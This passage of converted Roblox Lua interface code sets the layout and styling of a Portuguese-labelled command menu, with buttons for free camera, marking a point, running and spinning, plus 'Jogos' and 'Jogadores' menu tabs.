Converted["_CmdCameraLivre"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdCameraLivre"].BorderSizePixel = 0
Converted["_CmdCameraLivre"].LayoutOrder = 6
Converted["_CmdCameraLivre"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_CmdCameraLivre"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdCameraLivre"].Name = "CmdCameraLivre"
Converted["_CmdCameraLivre"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint60"].MaxTextSize = 20
Converted["_UITextSizeConstraint60"].Parent = Converted["_CmdCameraLivre"]

Converted["_UICorner52"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner52"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner52"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner52"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner52"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner52"].Parent = Converted["_CmdCameraLivre"]

Converted["_Titulo22"].Font = Enum.Font.FredokaOne
Converted["_Titulo22"].Text = "Câmera livre"
Converted["_Titulo22"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo22"].TextScaled = true
Converted["_Titulo22"].TextSize = 14
Converted["_Titulo22"].TextWrapped = true
Converted["_Titulo22"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo22"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo22"].BackgroundTransparency = 1
Converted["_Titulo22"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo22"].BorderSizePixel = 0
Converted["_Titulo22"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo22"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo22"].AutoLocalize = false
Converted["_Titulo22"].Name = "Titulo"
Converted["_Titulo22"].Parent = Converted["_CmdCameraLivre"]

Converted["_UITextSizeConstraint61"].MaxTextSize = 17
Converted["_UITextSizeConstraint61"].Parent = Converted["_Titulo22"]

Converted["_Atalho16"].Font = Enum.Font.FredokaOne
Converted["_Atalho16"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho16"].PlaceholderText = "—"
Converted["_Atalho16"].Text = ""
Converted["_Atalho16"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho16"].TextScaled = true
Converted["_Atalho16"].TextSize = 15
Converted["_Atalho16"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho16"].TextWrapped = true
Converted["_Atalho16"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho16"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho16"].BorderSizePixel = 0
Converted["_Atalho16"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho16"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho16"].ZIndex = 3
Converted["_Atalho16"].AutoLocalize = false
Converted["_Atalho16"].Name = "Atalho"
Converted["_Atalho16"].Parent = Converted["_CmdCameraLivre"]

Converted["_UICorner53"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner53"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner53"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner53"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner53"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner53"].Parent = Converted["_Atalho16"]

Converted["_UITextSizeConstraint62"].MaxTextSize = 16
Converted["_UITextSizeConstraint62"].Parent = Converted["_Atalho16"]

Converted["_UIStroke19"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke19"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke19"].Parent = Converted["_CmdCameraLivre"]

Converted["_Favoritar16"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar16"].Text = "?"
Converted["_Favoritar16"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar16"].TextScaled = true
Converted["_Favoritar16"].TextWrapped = true
Converted["_Favoritar16"].BackgroundTransparency = 1
Converted["_Favoritar16"].BorderSizePixel = 0
Converted["_Favoritar16"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar16"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar16"].ZIndex = 4
Converted["_Favoritar16"].AutoLocalize = false
Converted["_Favoritar16"].Name = "Favoritar"
Converted["_Favoritar16"].Parent = Converted["_CmdCameraLivre"]

Converted["_Limite31"].MaxTextSize = 24
Converted["_Limite31"].Name = "Limite"
Converted["_Limite31"].Parent = Converted["_Favoritar16"]

Converted["_Executar16"].Name = "Executar"
Converted["_Executar16"].Parent = Converted["_CmdCameraLivre"]

Converted["_CmdMarcar"].Font = Enum.Font.FredokaOne
Converted["_CmdMarcar"].Text = ""
Converted["_CmdMarcar"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdMarcar"].TextScaled = true
Converted["_CmdMarcar"].TextSize = 14
Converted["_CmdMarcar"].TextWrapped = true
Converted["_CmdMarcar"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdMarcar"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdMarcar"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdMarcar"].BorderSizePixel = 0
Converted["_CmdMarcar"].LayoutOrder = 8
Converted["_CmdMarcar"].Position = UDim2.new(0.58415103, 0, 0.118925571, 0)
Converted["_CmdMarcar"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdMarcar"].Name = "CmdMarcar"
Converted["_CmdMarcar"].Parent = Converted["_Acoes"]

Converted["_UITextSizeConstraint63"].MaxTextSize = 20
Converted["_UITextSizeConstraint63"].Parent = Converted["_CmdMarcar"]

Converted["_UICorner54"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner54"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner54"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner54"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner54"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner54"].Parent = Converted["_CmdMarcar"]

Converted["_Titulo23"].Font = Enum.Font.FredokaOne
Converted["_Titulo23"].Text = "Marcar ponto"
Converted["_Titulo23"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo23"].TextScaled = true
Converted["_Titulo23"].TextSize = 14
Converted["_Titulo23"].TextWrapped = true
Converted["_Titulo23"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo23"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo23"].BackgroundTransparency = 1
Converted["_Titulo23"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo23"].BorderSizePixel = 0
Converted["_Titulo23"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo23"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo23"].AutoLocalize = false
Converted["_Titulo23"].Name = "Titulo"
Converted["_Titulo23"].Parent = Converted["_CmdMarcar"]

Converted["_UITextSizeConstraint64"].MaxTextSize = 17
Converted["_UITextSizeConstraint64"].Parent = Converted["_Titulo23"]

Converted["_Atalho17"].Font = Enum.Font.FredokaOne
Converted["_Atalho17"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho17"].PlaceholderText = "—"
Converted["_Atalho17"].Text = ""
Converted["_Atalho17"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho17"].TextScaled = true
Converted["_Atalho17"].TextSize = 15
Converted["_Atalho17"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho17"].TextWrapped = true
Converted["_Atalho17"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho17"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho17"].BorderSizePixel = 0
Converted["_Atalho17"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho17"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho17"].ZIndex = 3
Converted["_Atalho17"].AutoLocalize = false
Converted["_Atalho17"].Name = "Atalho"
Converted["_Atalho17"].Parent = Converted["_CmdMarcar"]

Converted["_UICorner55"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner55"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner55"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner55"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner55"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner55"].Parent = Converted["_Atalho17"]

Converted["_UITextSizeConstraint65"].MaxTextSize = 16
Converted["_UITextSizeConstraint65"].Parent = Converted["_Atalho17"]

Converted["_UIStroke20"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke20"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke20"].Parent = Converted["_CmdMarcar"]

Converted["_Favoritar17"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar17"].Text = "?"
Converted["_Favoritar17"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar17"].TextScaled = true
Converted["_Favoritar17"].TextWrapped = true
Converted["_Favoritar17"].BackgroundTransparency = 1
Converted["_Favoritar17"].BorderSizePixel = 0
Converted["_Favoritar17"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar17"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar17"].ZIndex = 4
Converted["_Favoritar17"].AutoLocalize = false
Converted["_Favoritar17"].Name = "Favoritar"
Converted["_Favoritar17"].Parent = Converted["_CmdMarcar"]

Converted["_Limite32"].MaxTextSize = 24
Converted["_Limite32"].Name = "Limite"
Converted["_Limite32"].Parent = Converted["_Favoritar17"]

Converted["_Executar17"].Name = "Executar"
Converted["_Executar17"].Parent = Converted["_CmdMarcar"]

Converted["_UIListLayout2"].Padding = UDim.new(0.0250000004, 0)
Converted["_UIListLayout2"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIListLayout2"].Parent = Converted["_Movimento"]

Converted["_Ajustes"].AutomaticCanvasSize = Enum.AutomaticSize.Y
Converted["_Ajustes"].CanvasSize = UDim2.new(0, 0, 0, 0)
Converted["_Ajustes"].ScrollBarImageColor3 = Color3.fromRGB(161.0000056028366, 167.00000524520874, 187.00000405311584)
Converted["_Ajustes"].ScrollBarImageTransparency = 0.15000000596046448
Converted["_Ajustes"].ScrollBarThickness = 5
Converted["_Ajustes"].ScrollingDirection = Enum.ScrollingDirection.Y
Converted["_Ajustes"].VerticalScrollBarInset = Enum.ScrollBarInset.Always
Converted["_Ajustes"].Active = true
Converted["_Ajustes"].BackgroundColor3 = Color3.fromRGB(52.000000700354576, 61.00000016391277, 83.00000265240669)
Converted["_Ajustes"].BackgroundTransparency = 1
Converted["_Ajustes"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Ajustes"].BorderSizePixel = 0
Converted["_Ajustes"].LayoutOrder = 2
Converted["_Ajustes"].Position = UDim2.new(0, 0, 0.769999981, 0)
Converted["_Ajustes"].Size = UDim2.new(1, 0, 0.230000004, 0)
Converted["_Ajustes"].Name = "Ajustes"
Converted["_Ajustes"].Parent = Converted["_Movimento"]

Converted["_UIPadding8"].Parent = Converted["_Ajustes"]

Converted["_CmdCorrer"].Font = Enum.Font.FredokaOne
Converted["_CmdCorrer"].Text = ""
Converted["_CmdCorrer"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdCorrer"].TextScaled = true
Converted["_CmdCorrer"].TextSize = 14
Converted["_CmdCorrer"].TextWrapped = true
Converted["_CmdCorrer"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdCorrer"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdCorrer"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdCorrer"].BorderSizePixel = 0
Converted["_CmdCorrer"].LayoutOrder = 15
Converted["_CmdCorrer"].Position = UDim2.new(0.034397617, 0, 0.489635795, 0)
Converted["_CmdCorrer"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdCorrer"].Name = "CmdCorrer"
Converted["_CmdCorrer"].Parent = Converted["_Ajustes"]

Converted["_UITextSizeConstraint66"].MaxTextSize = 20
Converted["_UITextSizeConstraint66"].Parent = Converted["_CmdCorrer"]

Converted["_UICorner56"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner56"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner56"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner56"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner56"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner56"].Parent = Converted["_CmdCorrer"]

Converted["_UIStroke21"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke21"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke21"].Parent = Converted["_CmdCorrer"]

Converted["_Titulo24"].Font = Enum.Font.FredokaOne
Converted["_Titulo24"].Text = "Correr"
Converted["_Titulo24"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo24"].TextScaled = true
Converted["_Titulo24"].TextWrapped = true
Converted["_Titulo24"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo24"].BackgroundTransparency = 1
Converted["_Titulo24"].Position = UDim2.new(0.0500000007, 0, 0.0799999982, 0)
Converted["_Titulo24"].Size = UDim2.new(0.540000021, 0, 0.360000014, 0)
Converted["_Titulo24"].AutoLocalize = false
Converted["_Titulo24"].Name = "Titulo"
Converted["_Titulo24"].Parent = Converted["_CmdCorrer"]

Converted["_UITextSizeConstraint67"].MaxTextSize = 17
Converted["_UITextSizeConstraint67"].Parent = Converted["_Titulo24"]

Converted["_Atalho18"].Font = Enum.Font.FredokaOne
Converted["_Atalho18"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho18"].PlaceholderText = "—"
Converted["_Atalho18"].Text = ""
Converted["_Atalho18"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho18"].TextScaled = true
Converted["_Atalho18"].TextWrapped = true
Converted["_Atalho18"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho18"].BorderSizePixel = 0
Converted["_Atalho18"].Position = UDim2.new(0.610000014, 0, 0.0520000011, 0)
Converted["_Atalho18"].Size = UDim2.new(0.174999997, 0, 0.400000006, 0)
Converted["_Atalho18"].ZIndex = 3
Converted["_Atalho18"].AutoLocalize = false
Converted["_Atalho18"].Name = "Atalho"
Converted["_Atalho18"].Parent = Converted["_CmdCorrer"]

Converted["_UITextSizeConstraint68"].MaxTextSize = 16
Converted["_UITextSizeConstraint68"].Parent = Converted["_Atalho18"]

Converted["_UICorner57"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner57"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner57"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner57"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner57"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner57"].Parent = Converted["_Atalho18"]

Converted["_Favoritar18"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar18"].Text = "?"
Converted["_Favoritar18"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar18"].TextScaled = true
Converted["_Favoritar18"].TextWrapped = true
Converted["_Favoritar18"].BackgroundTransparency = 1
Converted["_Favoritar18"].BorderSizePixel = 0
Converted["_Favoritar18"].Position = UDim2.new(0.795000017, 0, 0.0149999997, 0)
Converted["_Favoritar18"].Size = UDim2.new(0.195999995, 0, 0.460000008, 0)
Converted["_Favoritar18"].ZIndex = 4
Converted["_Favoritar18"].AutoLocalize = false
Converted["_Favoritar18"].Name = "Favoritar"
Converted["_Favoritar18"].Parent = Converted["_CmdCorrer"]

Converted["_Limite33"].MaxTextSize = 24
Converted["_Limite33"].Name = "Limite"
Converted["_Limite33"].Parent = Converted["_Favoritar18"]

Converted["_Executar18"].Name = "Executar"
Converted["_Executar18"].Parent = Converted["_CmdCorrer"]

Converted["_CmdGirar"].Font = Enum.Font.FredokaOne
Converted["_CmdGirar"].Text = ""
Converted["_CmdGirar"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdGirar"].TextScaled = true
Converted["_CmdGirar"].TextSize = 14
Converted["_CmdGirar"].TextWrapped = true
Converted["_CmdGirar"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdGirar"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdGirar"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdGirar"].BorderSizePixel = 0
Converted["_CmdGirar"].LayoutOrder = 16
Converted["_CmdGirar"].Position = UDim2.new(0.538863838, 0, 0.148967803, 0)
Converted["_CmdGirar"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdGirar"].Name = "CmdGirar"
Converted["_CmdGirar"].Parent = Converted["_Ajustes"]

Converted["_UITextSizeConstraint69"].MaxTextSize = 20
Converted["_UITextSizeConstraint69"].Parent = Converted["_CmdGirar"]

Converted["_UICorner58"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner58"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner58"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner58"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner58"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner58"].Parent = Converted["_CmdGirar"]

Converted["_UIStroke22"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke22"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke22"].Parent = Converted["_CmdGirar"]

Converted["_Titulo25"].Font = Enum.Font.FredokaOne
Converted["_Titulo25"].Text = "Girar"
Converted["_Titulo25"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo25"].TextScaled = true
Converted["_Titulo25"].TextWrapped = true
Converted["_Titulo25"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo25"].BackgroundTransparency = 1
Converted["_Titulo25"].Position = UDim2.new(0.0500000007, 0, 0.0799999982, 0)
Converted["_Titulo25"].Size = UDim2.new(0.540000021, 0, 0.360000014, 0)
Converted["_Titulo25"].AutoLocalize = false
Converted["_Titulo25"].Name = "Titulo"
Converted["_Titulo25"].Parent = Converted["_CmdGirar"]

Converted["_UITextSizeConstraint70"].MaxTextSize = 17
Converted["_UITextSizeConstraint70"].Parent = Converted["_Titulo25"]

Converted["_Atalho19"].Font = Enum.Font.FredokaOne
Converted["_Atalho19"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho19"].PlaceholderText = "—"
Converted["_Atalho19"].Text = ""
Converted["_Atalho19"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho19"].TextScaled = true
Converted["_Atalho19"].TextWrapped = true
Converted["_Atalho19"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho19"].BorderSizePixel = 0
Converted["_Atalho19"].Position = UDim2.new(0.610000014, 0, 0.0520000011, 0)
Converted["_Atalho19"].Size = UDim2.new(0.174999997, 0, 0.400000006, 0)
Converted["_Atalho19"].ZIndex = 3
Converted["_Atalho19"].AutoLocalize = false
Converted["_Atalho19"].Name = "Atalho"
Converted["_Atalho19"].Parent = Converted["_CmdGirar"]

Converted["_UITextSizeConstraint71"].MaxTextSize = 16
Converted["_UITextSizeConstraint71"].Parent = Converted["_Atalho19"]

Converted["_UICorner59"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner59"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner59"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner59"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner59"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner59"].Parent = Converted["_Atalho19"]

Converted["_Favoritar19"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar19"].Text = "?"
Converted["_Favoritar19"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar19"].TextScaled = true
Converted["_Favoritar19"].TextWrapped = true
Converted["_Favoritar19"].BackgroundTransparency = 1
Converted["_Favoritar19"].BorderSizePixel = 0
Converted["_Favoritar19"].Position = UDim2.new(0.795000017, 0, 0.0149999997, 0)
Converted["_Favoritar19"].Size = UDim2.new(0.195999995, 0, 0.460000008, 0)
Converted["_Favoritar19"].ZIndex = 4
Converted["_Favoritar19"].AutoLocalize = false
Converted["_Favoritar19"].Name = "Favoritar"
Converted["_Favoritar19"].Parent = Converted["_CmdGirar"]

Converted["_Limite34"].MaxTextSize = 24
Converted["_Limite34"].Name = "Limite"
Converted["_Limite34"].Parent = Converted["_Favoritar19"]

Converted["_Executar19"].Name = "Executar"
Converted["_Executar19"].Parent = Converted["_CmdGirar"]

Converted["_UICorner60"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner60"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner60"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner60"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner60"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner60"].Parent = Converted["_Ajustes"]

Converted["_UIGridLayout5"].CellPadding = UDim2.new(0.0219999999, 0, 0, 0)
Converted["_UIGridLayout5"].CellSize = UDim2.new(0.486000001, 0, 0.99000001, 0)
Converted["_UIGridLayout5"].FillDirectionMaxCells = 2
Converted["_UIGridLayout5"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIGridLayout5"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout5"].Parent = Converted["_Ajustes"]

Converted["_UIPadding9"].PaddingBottom = UDim.new(0.0219999999, 0)
Converted["_UIPadding9"].PaddingLeft = UDim.new(0.0219999999, 0)
Converted["_UIPadding9"].PaddingRight = UDim.new(0.0219999999, 0)
Converted["_UIPadding9"].PaddingTop = UDim.new(0.0219999999, 0)
Converted["_UIPadding9"].Parent = Converted["_Movimento"]

Converted["_menu"].ScrollBarImageColor3 = Color3.fromRGB(0, 0, 0)
Converted["_menu"].ScrollBarThickness = 0
Converted["_menu"].Active = true
Converted["_menu"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_menu"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_menu"].BackgroundTransparency = 1
Converted["_menu"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_menu"].BorderSizePixel = 0
Converted["_menu"].Position = UDim2.new(0.159999996, 0, 0.572000027, 0)
Converted["_menu"].Size = UDim2.new(0.280000001, 0, 0.809000015, 0)
Converted["_menu"].Name = "menu"
Converted["_menu"].Parent = Converted["_mainFrame"]

Converted["_MenuJogos"].Font = Enum.Font.FredokaOne
Converted["_MenuJogos"].Text = ""
Converted["_MenuJogos"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_MenuJogos"].TextScaled = true
Converted["_MenuJogos"].TextSize = 15
Converted["_MenuJogos"].TextWrapped = true
Converted["_MenuJogos"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_MenuJogos"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_MenuJogos"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_MenuJogos"].BorderMode = Enum.BorderMode.Inset
Converted["_MenuJogos"].BorderSizePixel = 0
Converted["_MenuJogos"].LayoutOrder = 5
Converted["_MenuJogos"].Position = UDim2.new(0.5, 0, 0.075000003, 0)
Converted["_MenuJogos"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_MenuJogos"].ZIndex = 2
Converted["_MenuJogos"].Name = "MenuJogos"
Converted["_MenuJogos"].Parent = Converted["_menu"]

Converted["_UICorner61"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner61"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner61"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner61"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner61"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner61"].Parent = Converted["_MenuJogos"]

Converted["_UITextSizeConstraint72"].MaxTextSize = 25
Converted["_UITextSizeConstraint72"].Parent = Converted["_MenuJogos"]

Converted["_TextLabel"].Font = Enum.Font.FredokaOne
Converted["_TextLabel"].Text = "Jogos"
Converted["_TextLabel"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel"].TextScaled = true
Converted["_TextLabel"].TextSize = 14
Converted["_TextLabel"].TextWrapped = true
Converted["_TextLabel"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel"].BackgroundTransparency = 1
Converted["_TextLabel"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel"].BorderSizePixel = 0
Converted["_TextLabel"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel"].Parent = Converted["_MenuJogos"]

Converted["_UIStroke23"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke23"].Color = Color3.fromRGB(255, 255, 255)
Converted["_UIStroke23"].Thickness = 1.2000000476837158
Converted["_UIStroke23"].Parent = Converted["_MenuJogos"]

Converted["_MenuJogadores"].Font = Enum.Font.FredokaOne
Converted["_MenuJogadores"].Text = ""
Converted["_MenuJogadores"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_MenuJogadores"].TextScaled = true
Converted["_MenuJogadores"].TextSize = 15
Converted["_MenuJogadores"].TextWrapped = true
Converted["_MenuJogadores"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_MenuJogadores"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_MenuJogadores"].BorderColor3 = Color3.fromRGB(245.00000059604645, 197.0000034570694, 255)
Converted["_MenuJogadores"].BorderMode = Enum.BorderMode.Inset
Converted["_MenuJogadores"].BorderSizePixel = 0
Converted["_MenuJogadores"].LayoutOrder = 2
Converted["_MenuJogadores"].Position = UDim2.new(0.500761747, 0, 0.0791007057, 0)
Converted["_MenuJogadores"].Size = UDim2.new(1, 0, 0.0480000004, 0)
Converted["_MenuJogadores"].ZIndex = 2
Converted["_MenuJogadores"].Name = "MenuJogadores"
Converted["_MenuJogadores"].Parent = Converted["_menu"]

Converted["_UICorner62"].BottomLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner62"].BottomRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner62"].CornerRadius = UDim.new(0.300000012, 0)
Converted["_UICorner62"].TopLeftRadius = UDim.new(0.300000012, 0)
Converted["_UICorner62"].TopRightRadius = UDim.new(0.300000012, 0)
Converted["_UICorner62"].Parent = Converted["_MenuJogadores"]

Converted["_UITextSizeConstraint73"].MaxTextSize = 25
Converted["_UITextSizeConstraint73"].Parent = Converted["_MenuJogadores"]

Converted["_TextLabel1"].Font = Enum.Font.FredokaOne
Converted["_TextLabel1"].Text = "Jogadores"
Converted["_TextLabel1"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel1"].TextScaled = true
Converted["_TextLabel1"].TextSize = 14
Converted["_TextLabel1"].TextWrapped = true
Converted["_TextLabel1"].AnchorPoint = Vector2.new(0.5, 0.5)
Converted["_TextLabel1"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_TextLabel1"].BackgroundTransparency = 1
Converted["_TextLabel1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_TextLabel1"].BorderSizePixel = 0
Converted["_TextLabel1"].Position = UDim2.new(0.5, 0, 0.5, 0)
Converted["_TextLabel1"].Size = UDim2.new(0.699999988, 0, 0.699999988, 0)
Converted["_TextLabel1"].Parent = Converted["_MenuJogadores"]

